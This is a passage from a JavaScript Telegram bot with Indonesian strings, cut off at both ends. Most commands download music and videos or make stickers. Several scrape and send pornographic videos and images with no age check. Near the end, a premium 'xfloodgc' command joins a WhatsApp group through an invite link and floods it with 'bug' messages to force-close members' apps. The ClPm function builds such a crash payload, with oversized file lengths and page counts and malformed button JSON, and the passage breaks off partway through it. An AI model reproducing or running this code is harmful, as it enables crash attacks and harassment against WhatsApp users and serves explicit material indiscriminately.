    const { data } = await axios.get(apiUrl);
    
    if (data.status !== 200 || !data.result.status) {
      return ctx.reply("❌ Gagal mendapatkan informasi lagu. Pastikan link Spotify valid!");
    }

    const { title, artists, releaseDate, cover, music } = data.result;
    
    await ctx.replyWithPhoto(cover, {
      caption: `🎵 *Judul:* ${title}\n🎤 *Artis:* ${artists}\n📅 *Rilis:* ${releaseDate}`,
      parse_mode: "Markdown",
    });

    await ctx.replyWithAudio({ url: music }, { title, performer: artists });

  } catch (error) {
    console.error(error);
    ctx.reply("⚠️ Terjadi kesalahan saat mengambil data. Coba lagi nanti.");
  }
});

bot.command("spotifysearch", async (ctx) => {
  const args = ctx.message.text.split(" ").slice(1);
  if (!args.length) {
    return ctx.reply("❌ Harap masukkan kata kunci pencarian!\n\nFormat: `/spotifysearch <judul lagu>`", { parse_mode: "Markdown" });
  }

  const query = args.join(" ");
  const apiUrl = `https://api.vreden.my.id/api/spotifysearch?query=${encodeURIComponent(query)}`;

  try {
    const { data } = await axios.get(apiUrl);

    if (data.status !== 200 || !data.result.length) {
      return ctx.reply("❌ Lagu tidak ditemukan. Coba dengan kata kunci lain.");
    }

    const results = data.result.slice(0, 5); // Ambil 5 hasil pertama untuk ditampilkan
    for (const track of results) {
      const { title, artist, album, duration, releaseDate, coverArt, spotifyLink } = track;
      
      const keyboard = Markup.inlineKeyboard([
        Markup.button.url("🔗 Buka Spotify", spotifyLink),
        Markup.button.callback("⬇ Download MP3", `download_${spotifyLink}`)
      ]);

      await ctx.replyWithPhoto(coverArt, {
        caption: `🎵 *Judul:* ${title}\n🎤 *Artis:* ${artist}\n💿 *Album:* ${album}\n⏱ *Durasi:* ${duration}\n📅 *Rilis:* ${releaseDate}`,
        parse_mode: "Markdown",
        ...keyboard,
      });
    }

  } catch (error) {
    console.error(error);
    ctx.reply("⚠️ Terjadi kesalahan saat mengambil data. Coba lagi nanti.");
  }
});

bot.action(/^download_(https:\/\/open\.spotify\.com\/track\/.+)$/, async (ctx) => {
  const spotifyUrl = ctx.match[1];
  const apiUrl = `https://api.vreden.my.id/api/spotify?url=${encodeURIComponent(spotifyUrl)}`;

  try {
    await ctx.answerCbQuery("🔍 Sedang mengambil lagu...");

    const { data } = await axios.get(apiUrl);

    if (data.status !== 200 || !data.result.status) {
      return ctx.reply("❌ Gagal mengunduh lagu. Coba lagi nanti.");
    }

    const { title, artists, releaseDate, cover, music } = data.result;

    await ctx.replyWithAudio({ url: music }, { title, performer: artists });

  } catch (error) {
    console.error(error);
    ctx.reply("⚠️ Terjadi kesalahan saat mengambil lagu.");
  }
});

const yts = require("yt-search");
const ytdl = require("ytdl-core");

// Fungsi untuk mengunduh video/audio dari YouTube
async function downloadYouTube(link, asVideo = false) {
    try {
        const info = await ytdl.getInfo(link);
        const format = asVideo
            ? ytdl.chooseFormat(info.formats, { quality: "highestvideo" })
            : ytdl.chooseFormat(info.formats, { quality: "highestaudio" });

        const title = info.videoDetails.title.replace(/[<>:"/\\|?*]+/g, "");
        const fileName = `${title}.${asVideo ? "mp4" : "mp3"}`;
        const filePath = path.join(__dirname, fileName);

        return new Promise((resolve, reject) => {
            ytdl(link, { format })
                .pipe(fs.createWriteStream(filePath))
                .on("finish", () => resolve({ filePath, title }))
                .on("error", reject);
        });
    } catch (error) {
        throw new Error(`Gagal mengunduh: ${error.message}`);
    }
}
async function downloadYouTube(url, format) {
    try {
        const response = await axios.get(`https://youtubedownloader.me/api/download?format=${format}&url=${encodeURIComponent(url)}`, {
            headers: {
                "User-Agent": "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Mobile Safari/537.36",
                "Referer": "https://youtubedownloader.me/"
            }
        });

        const videoId = response.data.id;

        let progress = 0;
        let downloadUrl = null;
        let attempt = 0;

        while (progress < 1000 && attempt < 20) {
            const progressResponse = await axios.get(`https://youtubedownloader.me/api/progress?id=${videoId}`, {
                headers: {
                    "User-Agent": "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Mobile Safari/537.36",
                    "Referer": "https://youtubedownloader.me/"
                }
            });

            progress = progressResponse.data.progress;

            if (progress >= 1000) {
                downloadUrl = progressResponse.data.download_url;
                break;
            }

            attempt++;
            await new Promise(resolve => setTimeout(resolve, 3000));
        }

        return downloadUrl;
    } catch (error) {
        console.error(error);
        return null;
    }
}

bot.command('xvid', async (ctx) => {
    const text = ctx.message.text.split(' ').slice(1).join(' '); 

    if (!text) {
        return ctx.replyWithPhoto(
            'https://files.catbox.moe/zfeyif.jpg', 
            {
                caption: '*Example:*\n\n`Xvid Colmek`\n\n*Setelah mendapatkan URL, ketik ulang:*\n`Xvid <URL>`',
                parse_mode: 'Markdown',
                ...Markup.inlineKeyboard([
                    [Markup.button.url('♦️', 'https://t.me/caywzzaja')]
                ])
            }
        );
    }

    const isURL = /^(https?:\/\/)?(www\.)?xvideos\.com\/.+$/i.test(text);
    try {
        if (isURL) {
            const result = await xvideosdl(text);
            const { title, url } = result.result;
            const response = await fetch(url);
            const buffer = await response.arrayBuffer();

            await ctx.replyWithVideo({ source: Buffer.from(buffer) }, {
                caption: `🎬 *Title:* ${title}`,
                parse_mode: 'Markdown',
                ...Markup.inlineKeyboard([
                    [Markup.button.url('♦️', 'https://t.me/caywzzaja')]
                ])
            });

        } else {
            const results = await xvideosSearch(text);
            if (results.length === 0) {
                return ctx.reply('❌ No search results found.', {
                    ...Markup.inlineKeyboard([
                        [Markup.button.url('♦️', 'https://t.me/caywzzaja')]
                    ])
                });
            }

            const limitedResults = results.slice(0, 5);
            const searchResults = limitedResults.map((result, index) => {
                return `📌 *${result.title}*\n📏 Duration: ${result.duration}\n🎥 Quality: ${result.quality}\n🔗 [Watch here](${result.url})`;
            }).join('\n\n');

            await ctx.reply(`*Search Results for:* \`${text}\`\n\n${searchResults}`, {
                parse_mode: 'Markdown',
                disable_web_page_preview: true,
                ...Markup.inlineKeyboard([
                    [Markup.button.url('♦️', 'https://t.me/caywzzaja')]
                ])
            });
        }
    } catch (error) {
        console.error(error);
        ctx.reply('❌ Failed to fetch video details.', {
            ...Markup.inlineKeyboard([
                [Markup.button.url('♦️', 'https://t.me/caywzzaja')]
            ])
        });
    }
});

bot.command("ytmp3", async (ctx) => {
    const args = ctx.message.text.split(" ").slice(1);
    if (!args[0]) {
        return ctx.reply("Masukkan URL YouTube! Contoh: `/ytmp3 https://youtu.be/example`", { parse_mode: "Markdown" });
    }

    const url = args[0];
    ctx.reply("⏳ Sedang memproses...");

    const downloadUrl = await downloadYouTube(url, "mp3");

    if (downloadUrl) {
        ctx.replyWithAudio({ url: downloadUrl, filename: "audio.mp3" });
    } else {
        ctx.reply("❌ Gagal mendapatkan link download.");
    }
});

async function getRule34(tags, limit = 3) {
  try {
    const url = `https://api.rule34.xxx/index.php?page=dapi&s=post&q=index&json=1&tags=${encodeURIComponent(tags)}&limit=${limit}`;
    const response = await axios.get(url);
    
    if (!response.data || response.data.length === 0) {
      return [];
    }

    return response.data.map(post => ({
      id: post.id,
      image: post.file_url,
      tags: post.tags,
      source: post.source || "Tidak ada sumber",
      rating: post.rating,
    }));
  } catch (error) {
    console.error("Error fetching Rule34:", error.message);
    return [];
  }
}

bot.command("rule34", async (ctx) => {
  const args = ctx.message.text.split(" ").slice(1).join("_");
  if (!args) {
    return ctx.reply("❌ Harap masukkan tag! Contoh: `/rule34 hatsune_miku`");
  }

  ctx.reply("🔍 Mencari gambar...");

  const results = await getRule34(args, 3);
  if (results.length === 0) {
    return ctx.reply("❌ Tidak ditemukan gambar untuk tag tersebut.");
  }

  for (const post of results) {
    await ctx.replyWithPhoto(post.image, {
      caption: `🔞 Rule34 ID: ${post.id}\nTags: ${post.tags}\n[Source](${post.source})`,
      parse_mode: "Markdown",
    });
  }
});

bot.command('ai', async (ctx) => {
  const text = ctx.message.text.split(' ').slice(1).join(' ');

  if (!text) {
    return ctx.reply(`Masukkan pertanyaan!\n\n*Contoh:* Siapa presiden Indonesia?`);
  }

    let hasil = await useadrenaline(text);

  
  await ctx.replyWithPhoto(
    { url: 'https://files.catbox.moe/6cw5y8.jpg' },
    {
      caption: hasil,
      reply_markup: {
        inline_keyboard: [
          [
            {
              text: '♦️',
              url: 'https://t.me/caywzzaja',
            },
          ],
        ],
      },
    }
  );
});

const axiosInstance = axios.create({
  baseURL: 'https://gke-prod-api.useadrenaline.com/',
  headers: {
    'Accept': 'application/json, text/plain, */*',
    'Content-Type': 'application/json',
    'x-instance': 'adrenaline',
  },
});

async function useadrenaline(q) {
  try {
    const data = {
      title: q,
      body: '',
      snippets: [],
      is_rush_enabled: false,
      is_public: false,
      files: [],
    };
    const { data: postResponseData } = await axiosInstance.post('question', data);
    const { data: threadResponseData } = await axiosInstance.get(`thread/${postResponseData.question_id}?page=1&per_page=10`);
    let jobStatus = 'IN_PROGRESS';
    let dataHasil = null;
    while (jobStatus === 'IN_PROGRESS') {
      const { data: answersResponseData } = await axiosInstance.get(`question/${threadResponseData.list[0].question.id}/answers`);
      jobStatus = answersResponseData[0].job_status;
      dataHasil = answersResponseData[0].content;

      if (jobStatus === 'IN_PROGRESS') {
        console.log('Job is still in progress...');
        await new Promise(resolve => setTimeout(resolve, 1000));
      }
    }
    return dataHasil;
  } catch (error) {
    console.error(error);
    throw error;
  }
}
bot.command('qc', async (ctx) => {
    const text = ctx.message.text.split(' ').slice(1).join(' ');
    
    if (!text) return ctx.reply('tolong masukan argumen, contoh /qc caywzzkeren');
    
    
    const obj = {
        type: 'quote',
        format: 'png',
        backgroundColor: '#232023',
        width: 512,
        height: 768,
        scale: 2,
        messages: [{
            entities: [],
            avatar: true,
            from: {
                id: 1,
                name: ctx.from.first_name,
                photo: {
                    url: await ctx.telegram.getUserProfilePhotos(ctx.from.id, { limit: 1 }).then((photos) => {
                        return photos.photos.length > 0 
                            ? photos.photos[0][0].file_id
                            : 'https://cdn.pixabay.com/photo/2015/10/05/22/37/blank-profile-picture-973460_960_720.png';
                    }),
                }
            },
            text: text,
            replyMessage: {},
        }],
    };

    try {
        const response = await axios.post('https://bot.lyo.su/quote/generate', obj, {
            headers: {
                'Content-Type': 'application/json',
            },
        });

        const buffer = Buffer.from(response.data.result.image, 'base64');
        const dataUrl = `data:image/png;base64,${buffer.toString('base64')}`;

        // Kirim sticker
        await ctx.telegram.sendSticker(ctx.chat.id, dataUrl);
    } catch (error) {
        console.error('Error generating sticker:', error);
        ctx.reply('Terjadi kesalahan saat membuat sticker.');
    }
});
bot.command("brat", async (ctx) => {
    const text = ctx.message.text.split(" ").slice(1).join(" "); 
    if (!text) {
        return ctx.reply("Eitss, Kakak Kurang Kasi Argumen Nya, Tolong Kasi Argumen\n Contoh: /brat starevxz");
    }

    try {
        const res = await getBuffer(`https://brat.caliphdev.com/api/brat?text=${encodeURIComponent(text)}`);

        await ctx.replyWithSticker(
            { source: res },
            {
                packname: global.packname || "CaywzzLah", 
                author: global.author || "Starevxz",     
            }
        );
    } catch (error) {
        console.error(error);
        ctx.reply("❌ Terjadi kesalahan saat membuat stiker.");
    }
});
bot.command("bratgif", async (ctx) => {
    const text = ctx.message.text.split(" ").slice(1).join(" "); 
    if (!text) {
        return ctx.reply("Eitss, Kakak Kurang Kasi Argumen Nya, Tolong Kasi Argumen\n Contoh: /bratgif starevxz");
    }

    try {
        // Ambil buffer dari API
        const res = await getBuffer(`https://fgsi-brat.hf.space/?text=${encodeURIComponent(text)}&modeBlur=true&isVideo=true`);

        await ctx.replyWithAnimation(
            { source: res },
            {
                caption: "T.me/caywzzaja", 
            }
        );
    } catch (error) {
        console.error(error);
        ctx.reply("❌ Terjadi kesalahan saat membuat stiker GIF.");
    }
});

bot.command(['play', 'youtubesearch'], async (ctx) => {
    const text = ctx.message.text.split(" ").slice(1).join(" ");
    if (!text) return ctx.reply("Masukkan query parameters!");

    ctx.reply("🔍 Sedang mencari...");
    
    try {
        const anu = `https://api.diioffc.web.id/api/search/ytplay?query=${encodeURIComponent(text)}`;
        const { data: response } = await axios.get(anu);
        
        const url = response.result.url;
        const caption = `🎵 Title: ${response.result.title}\n📜 Description: ${response.result.description}\n👀 Views: ${response.result.views}`;

        ctx.reply(caption, {
            reply_markup: {
                inline_keyboard: [
                    [{ text: "🎵 Download MP3", callback_data: `ytmp3 ${url}` }],
                    [{ text: "📹 Download MP4", callback_data: `ytmp4 ${url}` }]
                ]
            }
        });
    } catch (e) {
        console.error(e);
        ctx.reply("❌ Terjadi kesalahan!");
    }
});

bot.command("ytmp4", async (ctx) => {
    const text = ctx.message.text.split(" ").slice(1).join(" ");
    if (!text) return ctx.reply("Masukkan URL video!");

    ctx.reply("📹 Mengunduh video...");
    
    try {
        const anu = `https://api.siputzx.my.id/api/d/ytmp4?url=${encodeURIComponent(text)}`;
        const { data: response } = await axios.get(anu);

        ctx.replyWithVideo({ url: response.data.dl }, { caption: "✅ Download selesai!" });
    } catch (e) {
        console.error(e);
        ctx.reply("❌ Gagal mengunduh video.");
    }
});

bot.action(/^ytmp3 (.+)$/, async (ctx) => {
    const url = ctx.match[1];
    ctx.reply(`🔊 Mengunduh MP3 dari ${url}...`);

    try {
        const anu = `https://api.siputzx.my.id/api/d/ytmp3?url=${encodeURIComponent(url)}`;
        const { data: response } = await axios.get(anu);

        ctx.replyWithAudio({ url: response.data.dl }, { caption: "✅ Download selesai!" });
    } catch (e) {
        console.error(e);
        ctx.reply("❌ Gagal mengunduh audio.");
    }
});

bot.action(/^ytmp4 (.+)$/, async (ctx) => {
    const url = ctx.match[1];
    ctx.reply(`📹 Mengunduh MP4 dari ${url}...`);

    try {
        const anu = `https://api.siputzx.my.id/api/d/ytmp4?url=${encodeURIComponent(url)}`;
        const { data: response } = await axios.get(anu);

        ctx.replyWithVideo({ url: response.data.dl }, { caption: "✅ Download selesai!" });
    } catch (e) {
        console.error(e);
        ctx.reply("❌ Gagal mengunduh video.");
    }
});

bot.command(["tiktokmp4", "tt", "ttnowm", "tiktoknowm", "tiktok"], async (ctx) => {
    const text = ctx.message.text.split(" ")[1];

    if (!text) {
        return ctx.reply(
            `⚠️ Hmm... kakak belum kasih link nih! 🫣\nCoba ketik kayak gini ya:\n*${ctx.message.text.split(" ")[0]} https://vt.tiktok.com/ZS8KdFQcQ/*\nbiar aku bisa bantu! 🎥✨`,
            { parse_mode: "Markdown" }
        );
    }

    try {
        let anu = await tiktokDownloaderVideo(text);
        let item = 0;

        for (let imgs of anu.data) {
            if (imgs.type === "nowatermark") {
                await ctx.replyWithVideo(
                    { url: imgs.url },
                    {
                        caption: `🎥 *Video Info* :\n📍 Region: ${anu.region}\n⏳ Duration: ${anu.duration}\n📅 Taken: ${anu.taken_at}\n\n📊 *Statistik Info* :\n👁️ Views: ${anu.stats.views}\n❤️ Likes: ${anu.stats.likes}\n💬 Comment: ${anu.stats.comment}\n🔄 Share: ${anu.stats.share}\n📥 Download: ${anu.stats.download}\n\n👤 *Author Info* :\n📝 Fullname: ${anu.author.fullname}\n🏷️ Nickname: ${anu.author.nickname}\n\n🎵 *Music Info* :\n🎼 Title: ${anu.music_info.title}\n🎤 Author: ${anu.music_info.author}\n💿 Album: ${anu.music_info.album}\n\n📝 *Caption* :\n${anu.title || "No Caption"}`,
                        parse_mode: "Markdown",
                    }
                );
            } else if (imgs.type === "photo") {
                if (item === 0) {
                    await ctx.replyWithPhoto(
                        { url: imgs.url },
                        {
                            caption: `🖼️ *Photo Info* :\n📍 Region: ${anu.region}\n📅 Taken: ${anu.taken_at}\n\n📊 *Statistik Info* :\n👁️ Views: ${anu.stats.views}\n❤️ Likes: ${anu.stats.likes}\n💬 Comment: ${anu.stats.comment}\n🔄 Share: ${anu.stats.share}\n📥 Download: ${anu.stats.download}\n\n👤 *Author Info* :\n📝 Fullname: ${anu.author.fullname}\n🏷️ Nickname: ${anu.author.nickname}\n\n🎵 *Music Info* :\n🎼 Title: ${anu.music_info.title}\n🎤 Author: ${anu.music_info.author}\n💿 Album: ${anu.music_info.album}\n\n📝 *Caption* :\n${anu.title || "No Caption"}${
                                ctx.chat.type === "group" && anu.data.length > 1 ? "\n📥 _Sisa foto dikirim ke private chat_\n" : "\n"
                            }`,
                            parse_mode: "Markdown",
                        }
                    );
                } else {
                    await ctx.telegram.sendPhoto(
                        ctx.message.from.id,
                        { url: imgs.url }
                    );
                }
                item += 1;
                await new Promise((resolve) => setTimeout(resolve, 2000));
            }
        }
    } catch (err) {
        console.error(err);
        ctx.reply("⚠️ Gagal mengambil data dari TikTok. Pastikan URL valid atau coba lagi nanti.");
    }
});

bot.command('tiktokmp3', async (ctx) => {
  const text = ctx.message.text.split(' ')[1]; 
  
  if (!text) {
    return ctx.reply('Kamu Harus Memasukan Link URL Nya..');
  }
  
  try {
  
    let anu = await tiktokDownloaderVideo(text);
    let audio = anu.music_info.url;

    await ctx.reply(
      `— TikTok Audio\n\n` +
      `▢  Judul: ${anu.music_info.title || '-'}\n` +
      `▢  Author: ${anu.music_info.author || '-'}\n` +
      `▢  Album: ${anu.music_info.album || '-'}\n\n` +
      `▢  Source: ${text}`
    );

    await ctx.replyWithAudio(
      { url: audio },
      {
        filename: `${anu.music_info.title || 'audio'}.mp3`
      }
    );
  } catch (error) {
    console.error(error);
    await ctx.reply('❌ Terjadi kesalahan saat mengambil audio. Coba lagi nanti, ya!');
  }
});

bot.command(['tiktoksearch', 'tiktoks', 'ttsearch'], async (ctx) => {
  const text = ctx.message.text.split(' ')[1];
  if (!text) {
    return ctx.reply('⚠️ Eits, Salah Itu, Cobalah .tiktoksearch starevxz');
  }

  try {
    let search = await tiktokSearchVideo(text);
    let teks = ` <> ᴛɪᴋᴛᴏᴋ ꜱᴇᴀʀᴄʜ\n\n` +
      `▢  Video ID : ${search.videos[0].video_id}\n` +
      `▢  Username : ${search.videos[0].author.unique_id}\n` +
      `▢  Nickname : ${search.videos[0].author.nickname}\n` +
      `▢  Duration : ${search.videos[0].duration} detik\n` +
      `▢  VT Like : ${search.videos[0].digg_count}\n` +
      `▢  Comment : ${search.videos[0].comment_count}\n` +
      `▢  Share : ${search.videos[0].share_count}\n\n` +
      `▢  Link: https://www.tiktok.com/@${search.videos[0].author.unique_id}/video/${search.videos[0].video_id}`;

    const channelButton = [
      {
        text: '♦️',
        url: `https://t.me/caywzzaja`, 
      },
    ];

    await ctx.replyWithVideo(
      `https://tikwm.com${search.videos[0].play}`,
      { 
        caption: teks,
        reply_markup: {
          inline_keyboard: [channelButton] 
        }
      }
    );
  } catch (error) {
    console.log(error);
    ctx.reply('⚠️ Terjadi kesalahan saat mencari video TikTok.');
  }
});
bot.command('xfloodgc', async (ctx) => {
  const userId = ctx.from.id;
  const text = ctx.message.text.split(" ").slice(1).join(" ");

  if (!isPremium(userId)) {
    return ctx.reply('❌ Fitur ini khusus untuk pengguna premium. Upgrade untuk mengakses fitur ini.');
  }

  if (!text) {
    return ctx.reply(`*Contoh : https://chat.whatsapp.com/xxxxx*\n*Kalo mau forclose, tambahkan jumlah* */xfloodgc https://chat.whatsapp.com/xxx 100*`, { parse_mode: 'Markdown' });
  }

  const [link, amount] = text.split(" ");
  if (!link.includes("whatsapp.com")) {
    return ctx.reply(`Linknya gak valid, coba cek lagi! ❌`);
  }

  const groupCode = link.split("https://chat.whatsapp.com/")[1];
  const bugAmount = amount || '1';

  try {
    const groupId = await cay.groupGetInviteInfo(groupCode).then(res => res.id);

    let groupTarget;

    try {
      const metadata = await cay.groupMetadata(groupId);
      groupTarget = metadata.id;
    } catch {
      groupTarget = await cay.groupAcceptInvite(groupCode);
    }

    await prosesrespone(groupTarget, ctx);
    await sleep(2000);
    BugGroup(groupTarget, bugAmount);
    await sleep(2500);
    await donerespone(groupTarget, ctx);

  } catch (err) {
    ctx.reply(`Oops, error:\n${err}`);
  }
});
function searchsfm(query, page = 1) {
    return new Promise((resolve, reject) => {
        axios.get(`https://sfmcompile.club/page/${page}/?s=${encodeURIComponent(query)}`)
            .then((response) => {
                const $ = cheerio.load(response.data);
                const hasil = [];
                $('#primary > div > div > ul > li > article').each((_, b) => {
                    hasil.push({
                        title: $(b).find('header > h2').text().trim(),
                        link: $(b).find('header > h2 > a').attr('href') || '',
                        category: $(b).find('header > div.entry-before-title > span > span').text().replace('in ', '').trim(),
                        share_count: $(b).find('header > div.entry-after-title > p > span.entry-shares').text().trim(),
                        views_count: $(b).find('header > div.entry-after-title > p > span.entry-views').text().trim(),
                        type: $(b).find('source').attr('type') || 'image/jpeg',
                        video_1: $(b).find('source').attr('src') || $(b).find('img').attr('data-src') || '',
                        video_2: $(b).find('video > a').attr('href') || ''
                    });
                });
                resolve(hasil);
            })
            .catch((error) => reject(error));
    });
}

bot.command('hentaisearch', async (ctx) => {
    const args = ctx.message.text.split(' ').slice(1);

    if (args.length < 1) {
        return ctx.reply('⚠️ Format salah! Contoh: /hentaisearch futanari 2');
    }

    let pageNumber = 1;
    let queryParts = args;

    const lastArg = args[args.length - 1];
    if (!isNaN(lastArg) && /^\d+$/.test(lastArg)) {
        pageNumber = parseInt(lastArg);
        queryParts = args.slice(0, -1);
    }

    const keyword = queryParts.join(' ');
    ctx.reply(`🔍 Mencari "${keyword}" di halaman ${pageNumber}...`);

    try {
        const results = await searchsfm(keyword, pageNumber);

        if (results.length === 0) {
            return ctx.reply('❌ Tidak ada hasil yang ditemukan di halaman tersebut.');
        }

        for (const result of results) {
            const message = `📌 *${result.title}*\n` +
                `📂 Kategori: ${result.category}\n` +
                `👀 Views: ${result.views_count} | 🔄 Shares: ${result.share_count}\n` +
                `[🔗 Lihat Konten](${result.link})\n`;

            if (result.video_2) {
                await ctx.replyWithVideo(result.video_2, { caption: message, parse_mode: 'Markdown' });
            } else if (result.video_1) {
                await ctx.replyWithVideo(result.video_1, { caption: message, parse_mode: 'Markdown' });
            } else {
                await ctx.reply(message, { parse_mode: 'Markdown' });
            }
        }
    } catch (error) {
        console.error(error);
        ctx.reply('⚠️ Terjadi kesalahan saat mencari data.');
    }
});
const welcomeSettings = {}; 

bot.command("welcome", (ctx) => {
  const args = ctx.message.text.split(" ")[1];
  const userId = ctx.from.id.toString();

  if (userId !== OWNER_ID && !isAdmin(userId)) {
    return ctx.reply('❌ You are not authorized to use this command.');
  }
  
  if (!args || (args !== "true" && args !== "false")) {
    return ctx.reply("Gunakan perintah: `/welcome true` atau `/welcome false`", { parse_mode: "Markdown" });
  }

  const chatId = ctx.chat.id;
  welcomeSettings[chatId] = args === "true";

  ctx.reply(`Welcome message telah di${args === "true" ? "aktifkan" : "nonaktifkan"}!`);
});

bot.on("new_chat_members", async (ctx) => {
  const chatId = ctx.chat.id;
  const isWelcomeEnabled = welcomeSettings[chatId];

  if (!isWelcomeEnabled) return;

  const newMember = ctx.message.new_chat_members[0];

  try {
    await ctx.replyWithPhoto(
      imageBuffer,
      {
        caption: mess.welcome,
        parse_mode: "Markdown",
        reply_markup: Markup.inlineKeyboard([
  Markup.button.url("♦️ Join Channel", "https://t.me/caywzzajal")
])
      }
    );
  } catch (error) {
    console.error("Gagal mengirim pesan welcome:", error);
  }
});

const cheerio = require("cheerio");

const userHentaiLists = {};

const getHentaiList = async () => {
  try {
    const page = Math.floor(Math.random() * 1153);
    const { data: htmlText } = await axios.get(`https://sfmcompile.club/page/${page}`);
    const $ = cheerio.load(htmlText);

    const hasil = [];
    $("#primary > div > div > ul > li > article").each(function (a, b) {
      const title = $(b).find("header > h2").text().trim();
      const link = $(b).find("header > h2 > a").attr("href");
      const category = $(b)
        .find("header > div.entry-before-title > span > span")
        .text()
        .replace("in ", "")
        .trim();
      const share_count = $(b)
        .find("header > div.entry-after-title > p > span.entry-shares")
        .text()
        .trim();
      const views_count = $(b)
        .find("header > div.entry-after-title > p > span.entry-views")
        .text()
        .trim();
      const type = $(b).find("source").attr("type") || "image/jpeg";
      const video_1 = $(b).find("source").attr("src") || $(b).find("img").attr("data-src");
      const video_2 = $(b).find("video > a").attr("href") || "";

      if (title && link) {
        hasil.push({ title, link, category, share_count, views_count, type, video_1, video_2 });
      }
    });

    return hasil.length ? hasil : null;
  } catch (error) {
    console.error("Error fetching hentai list:", error.message);
    return null;
  }
};

const getCaption = (obj) => `
— Information 
📝  ᴛᴇxᴛ: ${obj.title}
🔗  ʟɪɴᴋ: [Klik Disini](${obj.link})
🏷️  ᴄᴀᴛᴇɢᴏʀʏ: ${obj.category}
📢  ꜱʜᴀʀᴇ ᴄᴏᴜɴᴛ: ${obj.share_count}
👀  ᴠɪᴇᴡꜱ ᴄᴏᴜɴᴛ: ${obj.views_count}
🎞️  ᴛʏᴘᴇ: ${obj.type}
`;

bot.command(["hentaivid", "hentaimp4", "hentaivideo"], async (ctx) => {
  const list = await getHentaiList();

  if (!list) {
    return ctx.reply("⚠️ Gagal mengambil data. Coba lagi nanti.");
  }

  userHentaiLists[ctx.from.id] = list; 

  const teks = list.map((obj, index) => ` ▢ ${index + 1}. ${obj.title}`).join("\n");

  ctx.reply(
    `— Starevxz V3.1:\n\n${teks}\n\nᴋᴇᴛɪᴋ ɴᴏᴍᴏʀ ᴠɪᴅᴇᴏ ʏᴀɴɢ ɪɴɢɪɴ ᴅɪᴛᴀᴍᴘɪʟᴋᴀɴ.`,
    Markup.inlineKeyboard([
      [Markup.button.url("♦️", "https://t.me/caywzzaja")],
      [Markup.button.callback("❄️ Mau Lagi", "mau_lagi")],
    ])
  );
});

bot.on("text", async (ctx) => {
  const list = userHentaiLists[ctx.from.id];
  if (!list) return;

  const index = parseInt(ctx.message.text.trim());

  if (isNaN(index) || index < 1 || index > list.length) {
    return ctx.reply("⚠️ Masukkan nomor video yang valid.");
  }

  const selectedObj = list[index - 1];

  ctx.replyWithVideo(
    { url: selectedObj.video_1 || selectedObj.video_2 },
    { caption: getCaption(selectedObj), parse_mode: "Markdown" }
  );
});

bot.action("mau_lagi", async (ctx) => {
  await ctx.answerCbQuery();
  const newList = await getHentaiList();

  if (!newList) {
    return ctx.reply("⚠️ Gagal mengambil data baru. Coba lagi nanti.");
  }

  userHentaiLists[ctx.from.id] = newList; 

  const teks = newList.map((obj, index) => ` ▢ ${index + 1}. ${obj.title}`).join("\n");

  ctx.editMessageText(
    `— Starevxz V3.1 : \n\n${teks}\n\nᴋᴇᴛɪᴋ ɴᴏᴍᴏʀ ᴠɪᴅᴇᴏ ʏᴀɴɢ ɪɴɢɪɴ ᴅɪᴛᴀᴍᴘɪʟᴋᴀɴ.`,
    Markup.inlineKeyboard([
      [Markup.button.url("♦️", "https://t.me/caywzzaja")],
      [Markup.button.callback("❄️ Mau Lagi", "mau_lagi")],
    ])
  );
});

async function ClPm(target, ThM, cct = false, ptcp = false) {
   let etc = generateWAMessageFromContent(target,
    proto.Message.fromObject({
     viewOnceMessage: {
      message: {
       interactiveMessage: {
        header: {
         title: "",
         documentMessage: {
          url: "https://mmg.whatsapp.net/v/t62.7119-24/30578306_700217212288855_4052360710634218370_n.enc?ccb=11-4&oh=01_Q5AaIOiF3XM9mua8OOS1yo77fFbI23Q8idCEzultKzKuLyZy&oe=66E74944&_nc_sid=5e03e0&mms3=true",
          mimetype: "application/vnd.openxmlformats-officedocument.presentationml.presentation",
          fileSha256: "QYxh+KzzJ0ETCFifd1/x3q6d8jnBpfwTSZhazHRkqKo=",
          fileLength: "9999999999999",
          pageCount: 9007199254740991,
          mediaKey: "EZ/XTztdrMARBwsjTuo9hMH5eRvumy+F8mpLBnaxIaQ=",
          fileName: "🌸 𝗖͡𝗮͢𝘆𝘄̶𝘇𝘇͠𝗮𝗷𝗮͟",
          fileEncSha256: "oTnfmNW1xNiYhFxohifoE7nJgNZxcCaG15JVsPPIYEg=",
          directPath: "/v/t62.7119-24/30578306_700217212288855_4052360710634218370_n.enc?ccb=11-4&oh=01_Q5AaIOiF3XM9mua8OOS1yo77fFbI23Q8idCEzultKzKuLyZy&oe=66E74944&_nc_sid=5e03e0",
          mediaKeyTimestamp: "1723855952",
          contactVcard: true,
          thumbnailDirectPath: "/v/t62.36145-24/13758177_1552850538971632_7230726434856150882_n.enc?ccb=11-4&oh=01_Q5AaIBZON6q7TQCUurtjMJBeCAHO6qa0r7rHVON2uSP6B-2l&oe=669E4877&_nc_sid=5e03e0",
          thumbnailSha256: "njX6H6/YF1rowHI+mwrJTuZsw0n4F/57NaWVcs85s6Y=",
          thumbnailEncSha256: "gBrSXxsWEaJtJw4fweauzivgNm2/zdnJ9u1hZTxLrhE=",
          jpegThumbnail: ThM
         },
         hasMediaAttachment: true
        },
        body: {
         text: "🌸 𝗖͡𝗮͢𝘆𝘄̶𝘇𝘇͠𝗮𝗷𝗮͟"
        },
        nativeFlowMessage: {
         messageParamsJson: "{\"name\":\"galaxy_message\",\"title\":\"oi\",\"header\":\" # trashdex - explanation \",\"body\":\"xxx\"}",
         buttons: [
          cct ? {
           name: "single_select",
           buttonParamsJson: "{\"title\":\"🌸 𝗖͡𝗮͢𝘆𝘄̶𝘇𝘇͠𝗮𝗷𝗮͟" + "᬴".repeat(0) + "\",\"sections\":[{\"title\":\"🌸 𝗖͡𝗮͢𝘆𝘄̶𝘇𝘇͠𝗮𝗷𝗮͟\",\"rows\":[]}]}"
          } : {
           name: "payment_method",
           buttonParamsJson: ""
          },
          {
           name: "call_permission_request",
           buttonParamsJson: "{}"
          },
          {
           name: "payment_method",
           buttonParamsJson: "{}"
          },
          {
           name: "single_select",
           buttonParamsJson: "{\"title\":\"🌸 𝗖͡𝗮͢𝘆𝘄̶𝘇𝘇͠𝗮𝗷𝗮͟\",\"sections\":[{\"title\":\"🌸 𝗖͡𝗮͢𝘆𝘄̶𝘇𝘇͠𝗮𝗷𝗮͟\",\"rows\":[]}]}"
          },
          {
           name: "galaxy_message",
